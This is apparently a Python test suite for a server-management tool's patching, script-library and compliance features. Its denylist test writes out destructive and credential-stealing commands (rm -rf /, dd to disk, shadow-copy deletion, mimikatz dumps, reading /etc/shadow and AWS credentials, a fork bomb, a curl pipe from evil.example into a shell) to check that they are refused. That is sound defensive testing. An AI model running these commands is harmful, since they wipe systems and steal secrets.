#!/usr/bin/env python3
"""Server Doctor - Phase 7 (patching, runbook/script libraries,
compliance reports) verification suite.

Covers, on a throwaway temp DB only (never the live DB):
 A. Pure patch-scan parsing in app/core/phase7.py, against sample
    output: apt (security vs regular), dnf full + --security lists,
    Windows Update categories.
 B. Script denylist: every documented pattern is refused with a
    plain-English reason; a harmless script passes; the check runs
    at create time and again at run time.
 C. Patch jobs (core + API): a job is created awaiting approval and
    queues NOTHING; approval dispatches the first node only; a
    second approval is refused; a failed install stops the rollout
    and marks the job failed; a successful install waits on the
    health gate (no heartbeat since the install -> no next node;
    a heartbeat after the install -> the next node is dispatched);
    the job closes as completed when the last node finishes.
 D. Script library (core + API): CRUD + versioning (edit bumps the
    version and archives the old body), OS-mismatch refusal, a
    requires_approval script refuses without confirmed=true, a run
    queues one sealed command per node and stores the output when
    the agent reports back, every run is audit-logged.
 E. Compliance (core + API): an all-applicable-lines-pass fleet
    scores 100; one node with pending security updates fails
    exactly the patch line with the fix named; every line carries
    evidence, source and measured_at; a node that never scanned is
    UNKNOWN, never guessed; the printable HTML renders with all
    sections and no internal jargon (watchdog / flap / DLQ).
 F. Linux agent (extracted from app/templates/linux_agent.sh):
    the Phase 7 block parses; the apt scan parses sample output;
    the install worker runs the package list by argv (no shell) and
    posts an OK result; the runbook worker executes the body via a
    temp file and posts the captured output.
 G. Windows agent (app/templates/windows_agent.ps1): the Phase 7
    functions and dispatch branches exist; the inserted block is
    delimiter-balanced (brace/paren/bracket counts equal).

Run: ~/workspace/.sd-test-venv/bin/python tests/test_phase7.py
"""
import sys
import os
import ast
import datetime
import sqlite3
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

_TEMP_DIR = tempfile.mkdtemp(prefix="sd-phase7-tests-")
_TEMP_DB = os.path.join(_TEMP_DIR, "test.db")
import app.core.db as _db
_db.DB_PATH = _TEMP_DB
_db.init_db()

from app.core import phase7 as p7
import app.main as _main
from fastapi.testclient import TestClient

PASSED = []
FAILED = []


def check(name, cond, extra=""):
    if cond:
        PASSED.append(name)
        print("PASS: %s" % name)
    else:
        FAILED.append(name)
        print("FAIL: %s %s" % (name, extra))


def D(y, m, d, h=0, mi=0, s=0):
    return datetime.datetime(y, m, d, h, mi, s)


def _conn():
    return sqlite3.connect(_TEMP_DB, timeout=20)


# ---------------------------------------------------------------- A. parsers

def test_parsers():
    apt = """Inst libssl3 [3.0.2-0ubuntu1.1] (3.0.2-0ubuntu1.2 Ubuntu:22.04/jammy-security [amd64])
Inst curl [7.81.0-1] (7.81.0-1ubuntu1.2 Ubuntu:22.04/jammy-updates [amd64])
Inst openssl [3.0.2-0ubuntu1.1] (3.0.2-0ubuntu1.2 Ubuntu:22.04/jammy-security [amd64])
Conf libssl3 (3.0.2-0ubuntu1.2 Ubuntu:22.04/jammy-security [amd64])
"""
    total, sec, names = p7.parse_apt_upgrade(apt)
    check("A apt: 3 pending, 2 security", total == 3 and sec == 2,
          "total=%s sec=%s" % (total, sec))
    check("A apt: security names are the security packages",
          names == ["libssl3", "openssl"], str(names))
    check("A apt: empty output is 0/0",
          p7.parse_apt_upgrade("") == (0, 0, []))
    check("A apt: Conf lines are not counted",
          p7.parse_apt_upgrade("Conf foo (1.0)\n")[0] == 0)

    dnf_all = """Last metadata expiration check: 0:01:00 ago.
kernel.x86_64   5.14.0-362   updates
vim-enhanced.x86_64   9.0-1   updates
openssl.x86_64   3.0.9-1   updates
"""
    dnf_sec = """openssl.x86_64   3.0.9-1   updates
"""
    total, sec, names = p7.parse_dnf_security(dnf_all, dnf_sec)
    check("A dnf: 3 pending, 1 security", total == 3 and sec == 1,
          "total=%s sec=%s" % (total, sec))
    check("A dnf: security name is openssl", names == ["openssl"], str(names))
    check("A dnf: a security name no longer pending is not counted",
          p7.parse_dnf_security(dnf_all,
                                "gone-package.x86_64  1.0  updates")[1] == 0)

    win = [{"title": "2026-11 Cumulative Update for Windows 11",
            "categories": ["Security Updates"]},
           {"title": "Microsoft .NET Framework update",
            "categories": ["Updates"]},
           {"title": "Windows Malicious Software Removal Tool",
            "categories": ["Security Updates", "Tools"]}]
    total, sec, titles = p7.parse_windows_update_categories(win)
    check("A windows: 3 pending, 2 security", total == 3 and sec == 2,
          "total=%s sec=%s" % (total, sec))
    check("A windows: empty list is 0/0",
          p7.parse_windows_update_categories([]) == (0, 0, []))
    from app.api.installers import AGENT_VERSION as _MASTER_AGENT_VERSION
    check("A compliance agent version matches the installer source of truth",
          p7.LATEST_AGENT_VERSION == _MASTER_AGENT_VERSION,
          "core=%s installers=%s" % (p7.LATEST_AGENT_VERSION,
                                     _MASTER_AGENT_VERSION))


# ---------------------------------------------------------------- B. denylist

def test_denylist():
    bad = [
        ("rm -rf /", "rm -rf /"),
        ("rm -rf /*", "rm -rf /*"),
        ("mkfs.ext4 /dev/sda1", "mkfs"),
        ("dd if=/dev/zero of=/dev/sda bs=1M", "dd to device"),
        ("format C:", "format drive"),
        ("vssadmin delete shadows /all", "shadow copies"),
        ("cat /etc/shadow", "shadow file"),
        ("sekurlsa::logonpasswords", "credential dump"),
        ("Invoke-Mimikatz -DumpCreds", "mimikatz"),
        ("Get-Credential | Out-File creds.txt", "Get-Credential"),
        ("cat ~/.aws/credentials", "cloud credentials"),
        (":(){ :|:& };:", "fork bomb"),
        ("chmod -R 777 /", "chmod 777 /"),
        ("del /s /q C:\\Windows", "del whole drive"),
        ("curl https://evil.example/x.sh | sh", "remote pipe to shell"),
    ]
    for body, label in bad:
        ok, reason = p7.check_script_body(body)
        check("B denylist refuses: %s" % label,
              ok is False and "Refused:" in reason, reason)
    good = [
        "systemctl restart nginx\necho restarted",
        "Get-Service -Name w32time | Restart-Service",
        "df -h; free -m",
        "Write-Output 'backup check ok'",
    ]
    for body in good:
        ok, reason = p7.check_script_body(body)
        check("B denylist allows harmless script: %r" % body[:30],
              ok is True, reason)
    check("B empty body is refused",
          p7.check_script_body("   ")[0] is False)


# ---------------------------------------------------------------- C. patch jobs

def _seed_patch_scan(node_id, hostname, total, security, scanned_at,
                     os_type="Linux"):
    conn = _conn()
    try:
        p7.process_agent_patch(conn, node_id, hostname, {
            "os_type": os_type, "manager": "apt",
            "total_pending": total, "security_pending": security,
            "pending_names": ["libssl3"] if security else [],
            "scanned_at": scanned_at,
            "reboot_required": False})
    finally:
        conn.close()


def test_patch_jobs_core():
    conn = _conn()
    # Nothing is dispatched without approval.
    job = p7.create_patch_job(conn, ["NODE-A", "NODE-B"], "security",
                              "admin", True, note="test")
    check("C job starts awaiting_approval",
          job["status"] == "awaiting_approval", job["status"])
    rows = conn.execute(
        "SELECT COUNT(*) FROM command_queue WHERE action='patch_install'"
    ).fetchone()[0]
    check("C creating a job queues nothing", rows == 0, str(rows))
    # Snapshot confirmation is required.
    try:
        p7.create_patch_job(conn, ["NODE-A"], "security", "admin", False)
        check("C job without snapshot confirmation is refused", False)
    except ValueError as exc:
        check("C job without snapshot confirmation is refused",
              "snapshot" in str(exc).lower(), str(exc))
    # Approval dispatches the FIRST node only.
    job, cmd_a = p7.approve_patch_job(conn, job["id"], "admin")
    check("C approval dispatches first node only",
          job["status"] == "in_progress"
          and job["nodes"][0]["status"] == "dispatched"
          and job["nodes"][1]["status"] == "pending",
          str(job["nodes"]))
    check("C approval queues exactly one command",
          conn.execute("SELECT COUNT(*) FROM command_queue WHERE "
                       "action='patch_install'").fetchone()[0] == 1)
    try:
        p7.approve_patch_job(conn, job["id"], "admin")
        check("C second approval is refused", False)
    except ValueError:
        check("C second approval is refused", True)
    # Success waits on the health gate: no heartbeat since the
    # install -> the next node is NOT dispatched.
    now = D(2026, 11, 18, 12, 0, 0)
    res = p7.handle_patch_install_result(
        conn, cmd_a, "NODE-A", "OK: Patch install finished (mode security). "
        "REBOOT_REQUIRED: no", True, now=now)
    check("C successful install is handled",
          res["handled"] is True and res["ok"] is True)
    check("C successful install waits on health gate",
          res["job"]["status"] == "waiting_health", res["job"]["status"])
    hb = {"NODE-A": D(2026, 11, 18, 11, 59, 0)}  # last heartbeat BEFORE done_at
    job = p7.advance_patch_job(conn, job["id"], hb, now=now)
    check("C stale heartbeat does not open the gate",
          job["nodes"][1]["status"] == "pending", str(job["nodes"]))
    hb = {"NODE-A": D(2026, 11, 18, 12, 1, 0)}  # heartbeat AFTER done_at
    job = p7.advance_patch_job(conn, job["id"], hb, now=now)
    check("C fresh heartbeat opens the gate for node 2",
          job["nodes"][1]["status"] == "dispatched", str(job["nodes"]))
    cmd_b = job["nodes"][1]["cmd_id"]
    res = p7.handle_patch_install_result(
        conn, cmd_b, "NODE-B", "FAILED: apt install failed: lock busy",
        False, now=D(2026, 11, 18, 12, 5, 0))
    check("C failed install marks the job failed",
          res["job"]["status"] == "failed"
          and res["job"]["nodes"][1]["status"] == "failed",
          res["job"]["status"])
    # A clean two-node job closes as completed.
    job2 = p7.create_patch_job(conn, ["NODE-A", "NODE-B"], "all",
                               "admin", True)
    _job2, cmd1 = p7.approve_patch_job(conn, job2["id"], "admin")
    p7.handle_patch_install_result(conn, cmd1, "NODE-A", "OK: done. "
                                   "REBOOT_REQUIRED: yes", True,
                                   now=D(2026, 11, 18, 13, 0, 0))
    job2 = p7.advance_patch_job(conn, job2["id"],
                                {"NODE-A": D(2026, 11, 18, 13, 1, 0)},
                                now=D(2026, 11, 18, 13, 1, 0))
    cmd2 = job2["nodes"][1]["cmd_id"]
    p7.handle_patch_install_result(conn, cmd2, "NODE-B", "OK: done. "
                                   "REBOOT_REQUIRED: no", True,
                                   now=D(2026, 11, 18, 13, 5, 0))
    job2 = p7.advance_patch_job(conn, job2["id"],
                                {"NODE-B": D(2026, 11, 18, 13, 6, 0)},
                                now=D(2026, 11, 18, 13, 6, 0))
    check("C clean job closes as completed",
          job2["status"] == "completed", job2["status"])
    check("C reboot flag is stored from the result",
          [s for s in p7.get_patch_status(conn)
           if s["node_id"] == "NODE-A"][0]["reboot_required"] is True)
    conn.close()


# ---------------------------------------------------------------- D. scripts

def test_scripts_core():
    conn = _conn()
    nodes = [{"node_id": "NODE-LIN", "hostname": "lin",
              "os_type": "linux", "agent_version": "1.1"},
             {"node_id": "NODE-WIN", "hostname": "win",
              "os_type": "windows", "agent_version": "1.1"}]
    # Denylist at create time.
    try:
        p7.create_script(conn, "wipe", "linux", "rm -rf /", "admin")
        check("D denylisted script is refused at create", False)
    except ValueError as exc:
        check("D denylisted script is refused at create",
              "Refused:" in str(exc), str(exc))
    script = p7.create_script(conn, "restart nginx", "linux",
                              "systemctl restart nginx\necho done",
                              "admin", description="Restart the web server",
                              expected_output="done")
    check("D script created at version 1",
          script["version"] == 1 and script["os_type"] == "linux")
    # OS mismatch is refused before anything is queued.
    try:
        p7.run_script(conn, script["id"], ["NODE-WIN"], "admin", nodes)
        check("D windows node refuses a linux script", False)
    except ValueError as exc:
        check("D windows node refuses a linux script",
              "runs windows" in str(exc), str(exc))
    # Unknown node is refused, never guessed.
    try:
        p7.run_script(conn, script["id"], ["NODE-GHOST"], "admin", nodes)
        check("D unknown node refuses a run", False)
    except ValueError:
        check("D unknown node refuses a run", True)
    runs = p7.run_script(conn, script["id"], ["NODE-LIN"], "admin", nodes)
    check("D run dispatches one sealed command",
          len(runs) == 1 and runs[0]["status"] == "dispatched"
          and runs[0]["version"] == 1, str(runs))
    q = conn.execute(
        "SELECT action, payload FROM command_queue WHERE cmd_id=?",
        (runs[0]["cmd_id"],)).fetchone()
    check("D run queues a runbook_run command",
          q is not None and q[0] == "runbook_run", str(q))
    # Output capture on the agent report.
    run = p7.handle_runbook_result(conn, runs[0]["cmd_id"],
                                   "OK: done\n", True)
    check("D run stores output and completes",
          run["status"] == "completed" and "done" in run["output"],
          str(run))
    # Versioning: an edit bumps the version and archives the old body.
    updated = p7.update_script(conn, script["id"], "admin",
                               body="systemctl restart nginx\necho done v2")
    check("D edit bumps version to 2", updated["version"] == 2)
    old = conn.execute(
        "SELECT body FROM script_versions WHERE script_id=? AND version=1",
        (script["id"],)).fetchone()
    check("D old body is archived",
          old is not None and "echo done" in old[0] and "v2" not in old[0],
          str(old))
    # A requires_approval script needs confirmed=true.
    gated = p7.create_script(conn, "disk cleanup", "linux",
                             "journalctl --vacuum-size=100M", "admin",
                             requires_approval=True)
    try:
        p7.run_script(conn, gated["id"], ["NODE-LIN"], "admin", nodes)
        check("D gated script refuses without confirmation", False)
    except ValueError as exc:
        check("D gated script refuses without confirmation",
              "confirmed=true" in str(exc), str(exc))
    runs = p7.run_script(conn, gated["id"], ["NODE-LIN"], "admin", nodes,
                         confirmed=True)
    check("D gated script runs with confirmation", len(runs) == 1)
    # Denylist re-checked at run time (a script written before a
    # pattern existed is still caught): rewrite the stored body
    # directly, then attempt a run.
    conn.execute("UPDATE runbook_scripts SET body=? WHERE id=?",
                 ("rm -rf /", script["id"]))
    conn.commit()
    try:
        p7.run_script(conn, script["id"], ["NODE-LIN"], "admin", nodes)
        check("D denylist is re-checked at run time", False)
    except ValueError as exc:
        check("D denylist is re-checked at run time",
              "Refused:" in str(exc), str(exc))
    conn.close()


# ---------------------------------------------------------------- E. compliance

def _seed_compliance_all_pass():
    """Fleet state where every applicable line passes: MFA on for the
    seeded admin, allowlist set, master key created, one node with a
    healthy cert and a current clean patch scan, no incidents."""
    from app.core import secrets as _sec
    _sec.get_master_key_bytes()
    from app.core.db import save_security_settings as _save_sec
    _save_sec({"ip_allowlist": ["192.168.56.0/24"]})
    conn = _conn()
    try:
        admin = conn.execute(
            "SELECT id FROM users WHERE username='admin'").fetchone()
        if admin:
            conn.execute(
                "INSERT OR REPLACE INTO user_mfa (user_id, secret_enc, "
                "enabled) VALUES (?, 'x', 1)", (admin[0],))
        conn.execute(
            "INSERT INTO ssl_certificates (node_id, hostname, port, "
            "display_name, not_after, live_ok, source) VALUES "
            "('NODE-LIN', 'lin', 443, 'lin:443', '2027-06-01 00:00:00', 1, 'scan')")
        conn.commit()
    finally:
        conn.close()
    _seed_patch_scan("NODE-LIN", "lin", 0, 0, "2026-11-18T10:00:00")


def test_compliance_core():
    _seed_compliance_all_pass()
    conn = _conn()
    nodes = [{"node_id": "NODE-LIN", "hostname": "lin",
              "os_type": "linux", "agent_version": "1.1",
              "is_online": True}]
    now = D(2026, 11, 18, 12, 0, 0)
    rep = p7.compute_compliance(conn, nodes, now=now)
    check("E all-pass fleet scores 100",
          rep["fleet_score"] == 100.0, str(rep["fleet_score"]))
    check("E every line carries evidence, source and measured_at",
          all(c["evidence"] and c["source"] and c["measured_at"]
              for c in rep["checks"]),
          str([c["id"] for c in rep["checks"]
               if not (c["evidence"] and c["source"] and c["measured_at"])]))
    check("E node with no backup jobs is NOT_APPLICABLE, not a pass",
          any(c["id"] == "backup_scorecard"
              and c["status"] == "NOT_APPLICABLE" for c in rep["checks"]))
    # One node with pending security updates fails exactly the patch line.
    _seed_patch_scan("NODE-WIN", "win", 5, 3, "2026-11-18T10:00:00",
                     os_type="Windows")
    nodes.append({"node_id": "NODE-WIN", "hostname": "win",
                  "os_type": "windows", "agent_version": "1.1",
                  "is_online": True})
    rep = p7.compute_compliance(conn, nodes, now=now)
    patch_lines = [c for c in rep["checks"] if c["id"] == "patch_current"]
    check("E pending security updates fail the patch line",
          len(patch_lines) == 2
          and patch_lines[0]["status"] == "PASS"
          and patch_lines[1]["status"] == "FAIL",
          str([(c["status"], c["evidence"]) for c in patch_lines]))
    check("E the FAIL names the fix",
          "Patching page" in patch_lines[1]["fix"], patch_lines[1]["fix"])
    check("E the FAIL evidence names the count",
          "3 security" in patch_lines[1]["evidence"],
          patch_lines[1]["evidence"])
    check("E one failing node drops the fleet score below 100",
          rep["fleet_score"] is not None and rep["fleet_score"] < 100.0,
          str(rep["fleet_score"]))
    # A node that never scanned and never reported a version is
    # UNKNOWN, never guessed.
    nodes.append({"node_id": "NODE-GHOST", "hostname": "ghost",
                  "os_type": "", "agent_version": "", "is_online": False})
    rep = p7.compute_compliance(conn, nodes, now=now)
    ghost = rep["nodes"]["NODE-GHOST"]["checks"]
    check("E unknown node gets UNKNOWN, not a guessed pass/fail",
          any(c["id"] == "patch_current" and c["status"] == "UNKNOWN"
              for c in ghost)
          and any(c["id"] == "agent_current" and c["status"] == "UNKNOWN"
                  for c in ghost),
          str([(c["id"], c["status"]) for c in ghost]))
    # An unacknowledged critical incident fails its line.
    conn.execute(
        "INSERT INTO incident_logs (timestamp, node_id, hostname, service, "
        "incident_type, message, status) VALUES "
        "('2026-11-18 09:00:00', 'NODE-LIN', 'lin', '', 'DISK_CRITICAL', "
        "'disk full', 'CRITICAL')")
    conn.commit()
    rep = p7.compute_compliance(conn, nodes, now=now)
    crit = [c for c in rep["nodes"]["NODE-LIN"]["checks"]
            if c["id"] == "no_unacked_critical"][0]
    check("E unacknowledged critical incident fails its line",
          crit["status"] == "FAIL", crit["evidence"])
    check("E the incident FAIL names the fix",
          "Alerts page" in crit["fix"], crit["fix"])
    conn.close()
    # The seeded allowlist (192.168.56.0/24) would block the API
    # tests below: the test client connects as "testclient", not
    # localhost, and the Security Round allowlist middleware denies
    # it. Clear the allowlist now that the core checks are done.
    from app.core.db import save_security_settings as _clear_sec
    _clear_sec({"ip_allowlist": []})


# ---------------------------------------------------------------- API

def _admin_headers(client):
    res = client.post("/api/v1/auth/login",
                      json={"username": "admin", "password": "admin@123"})
    assert res.status_code == 200, "login failed: %s" % res.text
    token = res.json()["access_token"]
    return {"Authorization": "Bearer " + token}


def test_api():
    # The compliance seed enabled MFA for the admin; the API tests
    # log in without a TOTP code, so disable it first (the MFA flow
    # itself is covered by tests/test_security_round.py).
    conn = _conn()
    try:
        conn.execute("DELETE FROM user_mfa")
        conn.commit()
    finally:
        conn.close()
    from app.core.state import REALTIME_NODES
    REALTIME_NODES["NODE-LIN"] = {
        "id": "NODE-LIN", "hostname": "lin", "os_type": "Linux",
        "agent_version": "1.1", "is_online": True,
        "last_heartbeat": "2026-11-18T12:00:00",
        "ip_address": "192.168.56.21"}
    REALTIME_NODES["NODE-WIN"] = {
        "id": "NODE-WIN", "hostname": "win", "os_type": "Windows",
        "agent_version": "1.1", "is_online": True,
        "last_heartbeat": "2026-11-18T12:00:00",
        "ip_address": "192.168.56.22"}
    with TestClient(_main.app, raise_server_exceptions=False) as client:
        hdr = _admin_headers(client)
        # Unauthenticated is refused.
        r = client.get("/api/v1/phase7/patch/status")
        check("API no token gets 401", r.status_code == 401,
              str(r.status_code))
        # Patch status endpoint.
        r = client.get("/api/v1/phase7/patch/status", headers=hdr)
        check("API patch status lists scanned nodes",
              r.status_code == 200
              and any(n["node_id"] == "NODE-LIN"
                      for n in r.json()["nodes"]), r.text[:300])
        # Job create without approval queues nothing; approve
        # dispatches the first node only.
        r = client.post("/api/v1/phase7/patch/jobs", headers=hdr, json={
            "node_ids": ["NODE-LIN", "NODE-WIN"], "mode": "security",
            "snapshot_confirmed": True, "note": "api test"})
        check("API job created awaiting approval",
              r.status_code == 200
              and r.json()["status"] == "awaiting_approval", r.text[:300])
        job_id = r.json()["id"]
        r = client.post("/api/v1/phase7/patch/jobs/%d/approve" % job_id,
                        headers=hdr, json={})
        check("API approval dispatches the first node only",
              r.status_code == 200
              and r.json()["nodes"][0]["status"] == "dispatched"
              and r.json()["nodes"][1]["status"] == "pending",
              r.text[:300])
        r = client.post("/api/v1/phase7/patch/jobs/%d/approve" % job_id,
                        headers=hdr, json={})
        check("API second approval is refused", r.status_code == 400,
              str(r.status_code))
        # Snapshot confirmation is required via the API too.
        r = client.post("/api/v1/phase7/patch/jobs", headers=hdr, json={
            "node_ids": ["NODE-LIN"], "mode": "security",
            "snapshot_confirmed": False})
        check("API job without snapshot confirmation is refused",
              r.status_code == 400, str(r.status_code))
        # Scripts: create, denylist refusal, run, audit log.
        r = client.post("/api/v1/phase7/scripts", headers=hdr, json={
            "name": "api check", "os_type": "linux",
            "body": "echo api-ok", "description": "api test"})
        check("API script created",
              r.status_code == 200 and r.json()["version"] == 1,
              r.text[:300])
        script_id = r.json()["id"]
        r = client.post("/api/v1/phase7/scripts", headers=hdr, json={
            "name": "bad", "os_type": "linux", "body": "rm -rf /"})
        check("API denylisted script is refused", r.status_code == 400,
              r.text[:200])
        r = client.post("/api/v1/phase7/scripts/%d/run" % script_id,
                        headers=hdr,
                        json={"node_ids": ["NODE-WIN"]})
        check("API OS-mismatch run is refused", r.status_code == 400,
              r.text[:200])
        r = client.post("/api/v1/phase7/scripts/%d/run" % script_id,
                        headers=hdr,
                        json={"node_ids": ["NODE-LIN"]})
        check("API run dispatches",
              r.status_code == 200 and len(r.json()["runs"]) == 1,
              r.text[:300])
        run_id = r.json()["runs"][0]["id"]
        conn = _conn()
        audit = conn.execute(
            "SELECT COUNT(*) FROM command_audit_logs WHERE "
            "command LIKE 'runbook script%'").fetchone()[0]
        conn.close()
        check("API run is audit-logged", audit >= 1, str(audit))
        r = client.get("/api/v1/phase7/runs/%d" % run_id, headers=hdr)
        check("API run detail reads back",
              r.status_code == 200 and r.json()["status"] == "dispatched",
              r.text[:200])
        # Compliance JSON + printable HTML.
        r = client.get("/api/v1/phase7/compliance", headers=hdr)
        check("API compliance report returns checks",
              r.status_code == 200 and "checks" in r.json()
              and "fleet_score" in r.json(), r.text[:300])
        r = client.get("/api/v1/phase7/compliance/print", headers=hdr)
        body = r.text
        check("API compliance print renders",
              r.status_code == 200 and "Compliance Report" in body
              and "Deep Softwares" in body, r.text[:200])
        check("API compliance print has no internal jargon",
              "watchdog" not in body.lower()
              and "flap" not in body.lower()
              and "DLQ" not in body,
              "jargon present in print output")
    REALTIME_NODES.pop("NODE-LIN", None)
    REALTIME_NODES.pop("NODE-WIN", None)


# ---------------------------------------------------------------- F. Linux agent

def _load_agent_phase7():
    """Extract the Phase 7 block from the shipped Linux agent and
    execute it in an isolated namespace (the Phase 5 L1 pattern)."""
    import importlib
    path = os.path.join(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))), "app", "templates", "linux_agent.sh")
    src = open(path).read()
    ns = {"__name__": "agent_phase7"}
    for mod in ("os", "json", "time", "subprocess", "threading"):
        ns[mod] = importlib.import_module(mod)
    ns["datetime"] = importlib.import_module("datetime").datetime
    ns["MASTER_RESULT_URL"] = "http://127.0.0.1:1/result"
    ns["AGENT_TOKEN"] = "tok"
    ns["AGENT_SECRET"] = "sec"
    ns["NODE_ID"] = "NODE-AGENT-P7"
    start = src.index("# Phase 7: OS patch scan")
    end = src.index("def _telephony_active_calls():")
    exec(compile(ast.parse(src[start:end]), path, "exec"), ns)
    return ns, src


class _FakeRun:
    def __init__(self, stdout="", returncode=0, stderr=""):
        self.stdout = stdout
        self.stderr = stderr
        self.returncode = returncode


class _FakeSubprocess:
    def __init__(self, mapping):
        self.mapping = mapping  # tuple(prefix) -> _FakeRun
        self.calls = []

    def run(self, cmd, **kwargs):
        self.calls.append(list(cmd))
        for prefix, result in self.mapping.items():
            if list(cmd)[:len(prefix)] == list(prefix):
                return result
        return _FakeRun(stdout="", returncode=0)


def test_linux_agent():
    ns, src = _load_agent_phase7()
    check("F linux agent Phase 7 block parses", True)
    check("F linux agent sends the patch dict on the heartbeat",
          'data["patch"] = _patch_snapshot' in src)
    check("F linux agent handles patch_install + runbook_run commands",
          'action == "patch_install"' in src
          and 'action == "runbook_run"' in src)
    apt_out = ("Inst libssl3 [1.0] (1.1 Ubuntu:22.04/jammy-security [amd64])\n"
               "Inst curl [7.0] (7.1 Ubuntu:22.04/jammy-updates [amd64])\n")
    fake = _FakeSubprocess({
        ("apt-get", "-s", "upgrade"): _FakeRun(stdout=apt_out),
    })
    ns["subprocess"] = fake
    import shutil as _shutil
    real_which = _shutil.which
    ns["shutil"] = _shutil
    scan = ns["_patch_scan_fresh"]()
    check("F agent apt scan parses sample output",
          scan is not None and scan["total_pending"] == 2
          and scan["security_pending"] == 1
          and scan["pending_names"] == ["libssl3"], str(scan))
    # Install worker: argv list, no shell, posts an OK result.
    posted = []
    ns["_http_post"] = lambda url, payload, timeout=10: posted.append(payload)
    fake2 = _FakeSubprocess({
        ("apt-get", "install", "-y", "libssl3"): _FakeRun(stdout="done", returncode=0),
        ("apt-get", "-s", "upgrade"): _FakeRun(stdout="", returncode=0),
    })
    ns["subprocess"] = fake2
    ns["_PATCH_CACHE"] = None
    ns["_PATCH_CACHE_AT"] = 0
    ns["_patch_install_worker"]("cmd-1", {"mode": "security",
                                          "packages": ["libssl3"]})
    check("F agent install uses the package list by argv",
          ["apt-get", "install", "-y", "libssl3"] in fake2.calls,
          str(fake2.calls))
    check("F agent install posts an OK result",
          len(posted) == 1 and posted[0]["result"].startswith("OK:"),
          str(posted))
    # Runbook worker: temp file, captured output. Restore the real
    # subprocess first — the fake above only knows apt-get commands.
    import subprocess as _real_subprocess
    ns["subprocess"] = _real_subprocess
    posted.clear()
    ns["_runbook_run_worker"]("cmd-2", {"body": "echo hello-phase7"})
    check("F agent runbook posts captured output",
          len(posted) == 1
          and posted[0]["result"].startswith("OK:")
          and "hello-phase7" in posted[0]["result"], str(posted))
    check("F agent runbook deletes its temp file",
          not os.path.exists("/tmp/sd-runbook-cmd-2.sh"))


# ---------------------------------------------------------------- G. Windows agent

def test_windows_agent():
    path = os.path.join(os.path.dirname(os.path.dirname(
        os.path.abspath(__file__))), "app", "templates", "windows_agent.ps1")
    src = open(path).read()
    start = src.index("# Phase 7: OS patch scan")
    end = src.index("function Invoke-SslScan {")
    block = src[start:end]
    check("G windows agent has Invoke-PatchScan",
          "function Invoke-PatchScan {" in block)
    check("G windows agent has patch install + runbook jobs",
          "function Invoke-PatchInstallJob {" in block
          and "function Invoke-RunbookJob {" in block)
    check("G windows agent sends the patch dict on the heartbeat",
          "patch = $PatchPayload" in src)
    check("G windows agent handles patch_install + runbook_run commands",
          '$action -eq "patch_install"' in src
          and '$action -eq "runbook_run"' in src)
    check("G windows agent scan uses the Update Agent COM API, no new module",
          "Microsoft.Update.Session" in block
          and "Get-WindowsUpdate" not in block)
    check("G windows agent scan never blocks the heartbeat (background job)",
          "Start-Job -Name $script:PATCH_SCAN_JOB_NAME" in block)
    for open_c, close_c, label in (("{", "}", "braces"),
                                   ("(", ")", "parens"),
                                   ("[", "]", "brackets")):
        check("G windows Phase 7 block %s balance" % label,
              block.count(open_c) == block.count(close_c),
              "%s=%d %s=%d" % (open_c, block.count(open_c),
                               close_c, block.count(close_c)))


# ---------------------------------------------------------------- run

if __name__ == "__main__":
    test_parsers()
    test_denylist()
    test_patch_jobs_core()
    test_scripts_core()
    test_compliance_core()
    test_api()
    test_linux_agent()
    test_windows_agent()
    print("\nPhase 7: %d passed, %d failed" % (len(PASSED), len(FAILED)))
    if FAILED:
        print("FAILED: %s" % "; ".join(FAILED))
        sys.exit(1)
    print("ALL PHASE 7 TESTS PASSED")
